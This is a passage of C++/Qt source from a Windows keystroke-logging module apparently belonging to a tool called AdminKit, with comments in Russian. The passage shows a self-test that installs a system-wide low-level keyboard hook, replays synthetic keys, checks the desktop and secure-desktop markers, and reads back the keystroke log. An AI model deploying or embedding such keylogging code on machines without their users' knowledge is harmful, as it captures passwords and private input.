    g_path = wp;
    const QString desktopNow = QString::fromStdWString(input_desktop_name());
    if (!open_log(wp))
    {
        if (report)
            *report = QStringLiteral("не открыть файл: %1 (ошибка %2)")
                          .arg(path).arg(GetLastError());
        return false;
    }

    Logger logger;
    t_log = &logger;

    HHOOK h = SetWindowsHookExW(WH_KEYBOARD_LL, kb_proc, GetModuleHandleW(nullptr), 0);
    if (!h)
    {
        const DWORD e = GetLastError();
        if (g_log != INVALID_HANDLE_VALUE)
        {
            CloseHandle(g_log);
            g_log = INVALID_HANDLE_VALUE;
        }
        t_log = nullptr;
        if (report)
            *report = QStringLiteral("хук не встал, ошибка %1").arg(e);
        return false;
    }

    struct step { DWORD vk; DWORD scan; };
    const step seq[] = {
        { 'H', 0x23 }, { 'E', 0x12 }, { 'L', 0x26 }, { 'L', 0x26 }, { 'O', 0x18 },
        { VK_SPACE, 0x39 },
        { '1', 0x02 }, { '2', 0x03 }, { '3', 0x04 },
        { VK_RETURN, 0x1C },
        { VK_BACK, 0x0E },
        { VK_TAB, 0x0F },
        { VK_LEFT, 0x4B },
        { VK_F5, 0x3F },
        { VK_LSHIFT, 0x2A },
        { VK_CAPITAL, 0x3A },
    };

    for (const step &s : seq)
    {
        KBDLLHOOKSTRUCT k{};
        k.vkCode = s.vk;
        k.scanCode = s.scan;
        kb_proc(HC_ACTION, WM_KEYDOWN, reinterpret_cast<LPARAM>(&k));
    }

    const QString preview = recentKeys(200);

    // проверяем и маркер рабочего стола: он пишется первым замером
    g_deskLogged = false;
    g_deskStreak = 0;
    check_desktop();

    if (t_log && t_log->lastFg == nullptr)
        switch_window(nullptr);
    flush_log();

    UnhookWindowsHookEx(h);
    t_log = nullptr;
    CloseHandle(g_log);
    g_log = INVALID_HANDLE_VALUE;

    QFile f(path);
    bool ok = false;
    if (f.open(QIODevice::ReadOnly))
    {
        if (report)
            *report = QStringLiteral("thread: %1\ndesktop: %2\nsecure: %3\npreview: %4\n%5")
                          .arg(life,
                               desktopNow.isEmpty() ? QStringLiteral("(защищённый)") : desktopNow,
                               secureSeen.isEmpty() ? QStringLiteral("нет") : secureSeen,
                               preview, QString::fromUtf8(f.readAll()));
        f.close();
        ok = true;
    }
    else if (report)
    {
        *report = QStringLiteral("лог не читается обратно: %1").arg(path);
    }

    const bool previewOk = preview.contains(QStringLiteral("<SHIFT>")) &&
                           preview.contains(QStringLiteral("<CAPS>"));
    if (!previewOk && report)
        *report += QStringLiteral("\n[!] превью не поймало модификатор/лок-клавишу");
    return ok && previewOk;
}

} // namespace KeyLog

// Досброс буфера при выходе из AdminKit.
namespace {
struct Reaper
{
    ~Reaper()
    {
        if (g_thread.joinable() || g_secureThread.joinable())
            KeyLog::stop();
    }
} g_reaper;
}
